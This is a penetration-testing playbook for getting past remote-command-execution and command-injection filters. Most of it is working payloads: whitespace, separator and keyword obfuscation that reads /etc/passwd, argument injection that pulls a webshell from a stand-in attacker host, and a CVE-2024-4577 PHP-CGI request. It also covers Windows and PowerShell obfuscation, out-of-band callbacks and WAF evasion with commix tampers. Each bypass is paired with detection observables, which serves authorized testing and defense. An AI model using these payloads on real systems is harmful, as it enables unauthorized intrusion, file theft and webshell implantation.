# RCE / Command-Injection Bypass Playbook — `godmode-rce`

Each bypass is paired with the defense it defeats and the observable it leaves. Authorized testing only. Map the exact filter and shell (`sh`/`bash`/`cmd`/`powershell`) before crafting — a payload that fails is often just the wrong shell. When separators are truly gone, pivot to **argument injection** (`arsenal.md` §5).

---

## 1. Blocked whitespace — defeats filters stripping/blocking spaces

```bash
cat${IFS}/etc/passwd           {cat,/etc/passwd}            cat$IFS$9/etc/passwd
cat<>/etc/passwd               X=$'\t';cat${X}/etc/passwd   # tab via ANSI-C
cat${IFS%??}/etc/passwd        cat$'\x20'/etc/passwd
# brace expansion needs no spaces at all
{cat,/etc/passwd}   {ping,-c1,<id>.oast.site}
```
Observable: `${IFS}`, `{cmd,arg}`, `$IFS$9` literals in params.

## 2. Blocked separators — defeats `;|&`-blocklists

```bash
%0a   %0d%0a   (newline executes a new command in many contexts)
$(cmd)  `cmd`  (command substitution, no top-level separator)
a|cmd  (pipe; runs cmd even if a fails)   ||  &&  nested in substitution
# Windows
%0a   &   newline in a .bat/CGI context
```
If every separator is gone **and** input goes to an exec array, separators are *inert by design* → use **argument injection**, not more separators.

## 3. Keyword / command-name filters — defeats blocklists on `cat`, `whoami`, `nc`…

```bash
# quote / backslash / concat split the word (shell strips them before exec)
c''at /etc/passwd    c""at    c\at    ca$@t    ca${x}t   w"h"o"a"mi
# globbing reconstructs the path without naming the binary
/???/c?t /etc/pa??wd     /bin/cat$(echo)     /b*/c*t /etc/passwd
# base64 / hex / rev the whole command
$(echo aWQ=|base64 -d)   $(echo 696400|xxd -r -p)   $(rev<<<'di')
bash<<<$(base64 -d<<<aWQK)
# env-var / parameter reconstruction
a=/etc/passwd;cat $a     ${PATH:0:1}=/     ${HOME:0:1}
# call via alternate interpreter when the binary name is filtered
printf '...'|sh          python3 -c '...'
```
Observable: encoding density, `base64 -d`/`xxd`/`rev`, wildcard paths in params.

## 4. Quote / escapeshellarg hardening — pivot to argument injection

If output is wrapped in `escapeshellarg`/`escapeshellcmd` or passed as an array element, you cannot break the quoting — but a value beginning with `-`/`--` is still parsed as an **option** by the invoked binary. This is the modern primary bypass.

| Defeats | Technique |
|---|---|
| `escapeshellarg($x)` on a `curl $x` call | `-o /var/www/html/s.php http://<you>/s` (write webshell) |
| array exec `['git','clone',$x]` | `-c core.fsmonitor=id` / `ext::sh -c id` |
| `['tar','-xf',$x]` | `--checkpoint=1 --checkpoint-action=exec=id` |
| `['rsync',...,$x]` | `-e 'sh -c id'` |

Decision point: does the sink prepend `--` (end-of-options)? Confirm with `--version`/`--help` first. Full flag catalogue in `arsenal.md` §5; curated list: Sonar argument-injection-vectors.

## 5. Encoding-confusion argument injection — CVE-2024-4577 class

A layer between the request and the binary **transcodes** characters. Windows Best-Fit folds `0xAD` (soft hyphen) → `-`, so `%AD` in a PHP-CGI query string injects `-d`/`--`-style flags that passed the earlier filter as "not a hyphen." Generalize: look for any charset conversion (Best-Fit, Unicode normalization, homoglyph folding, iconv) between the WAF/validator and the command parser; a character that is harmless pre-conversion becomes a delimiter post-conversion.

DEVCORE's WorstFit (2025-01-09) generalises this beyond PHP: on code pages 125x/874 the fullwidth quote U+FF02 becomes `"`, which undoes `escapeshellarg` and `subprocess` quoting and splits one argument into several; environment-variable Best-Fit folding was also shown to slip past a WAF in front of a Perl CGI. Preconditions: Windows, ANSI-API target binary. Table and payloads: `arsenal.md` §5b. Also check the CVE-2024-4577 fix bypass CVE-2024-8926 (fixed 8.1.30 / 8.2.24 / 8.3.12).

```http
GET /x.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
```

## 5b. Batch-file re-parsing (BatBadBut) — defeats runtime argument escaping

On Windows, `CreateProcess` runs `.bat`/`.cmd` through `cmd.exe`, so an array-exec call that the runtime escaped for normal programs is parsed again with cmd rules (`"`, `&`, `%VAR%` expansion). `"&calc.exe` as an argument to a batch file breaks out; extensionless commands that resolve through `PATHEXT` to a batch file are affected too. Java won't fix; Python, Ruby, Go and Erlang only documented it (Flatt Security, 2024-04-09). Observable: `cmd.exe /c` child of the app process.

## 5c. Java `Runtime.exec(String)` tokenising

`Runtime.exec(String)` splits on whitespace and ignores quotes, so a payload with spaces arrives as several arguments. Using `${IFS}` instead of spaces keeps it one Java token that `sh -c` later expands (shown in ZDI's CVE-2025-20281 Cisco ISE analysis, 2025-07).

## 6. Node `shell:true` allowlist bypass — defeats command-name allowlists

If the app allowlists the command but still passes args with `child_process.*(cmd, args, {shell:true})` (or string form), shell metacharacters in an *argument* are interpreted by the spawned shell:

```text
allowed: "ping"   arg: "127.0.0.1; id"   -> spawn('ping 127.0.0.1; id', {shell:true}) runs id
```
Fix is `shell:false` + `execFile` with an array. Observable: app process spawning `/bin/sh -c`.

## 7. Windows-specific — defeats Unix-only signatures / char filters

```bat
who^ami            w"h"oami            who%cmdcmdline:~0,0%ami   (empty env-var split)
%HOMEDRIVE:~0,1%   %HOMEPATH:~0,1%     (build chars from env substrings)
cmd /c "set x=who&&set y=ami&&call %x%%y%"
```
PowerShell:
```powershell
powershell -enc <base64-UTF16LE>                 # encoded command dodges keyword filters
iex ([char]105+[char]100)                         # char-code build "id"
&('i'+'ex') (gc evil.ps1 -raw)                    # string-concat cmdlet name
```

## 8. Response-timing evasion — when timing won't register

If the app returns the HTTP response **before** the spawned command finishes (async/queued), time-based confirmation silently fails → use OAST (`& nslookup <id>.oast.site &`). Conversely, if OAST egress is blocked, fall back to writing output to a web-readable path and fetching it.

## 9. Length / inspection-limit evasion

- **Oversized/junk prefix** before the payload to exceed WAF body-inspection limits.
- **Chunked transfer-encoding / content-type confusion** so the WAF doesn't reassemble the body (pair with `godmode-request-smuggling`).
- **Short-payload golf**: `` `id` `` / `$(id)` avoid long keyword runs a WAF scores on.

## 10. commix tamper equivalents

```bash
commix -r req.txt --tamper=space2ifs,space2plus,backslashes,uninitializedvariable
commix -r req.txt --tamper=caret,doublequotes          # Windows
commix -r req.txt --tamper=rev                         # reverse the command (rev.py); printf2echo for printf-blocking targets
commix --list-tampers
```

## Detection note (for the report)
Each bypass leaves tells: `${IFS}`/brace/wildcard/base64 density in params, the web/app user spawning `sh -c`/`cmd /c`/`powershell`/`nslookup`/`curl`/`nc`, argument-injection flags (`--checkpoint-action`, `-oProxyCommand`, `core.fsmonitor`, `auto_prepend_file`) in process args, outbound DNS/HTTP beacons, and new files in web roots. Tie the chosen bypass to what the client's WAF/EDR did or didn't catch — a silent callback *is* the finding.
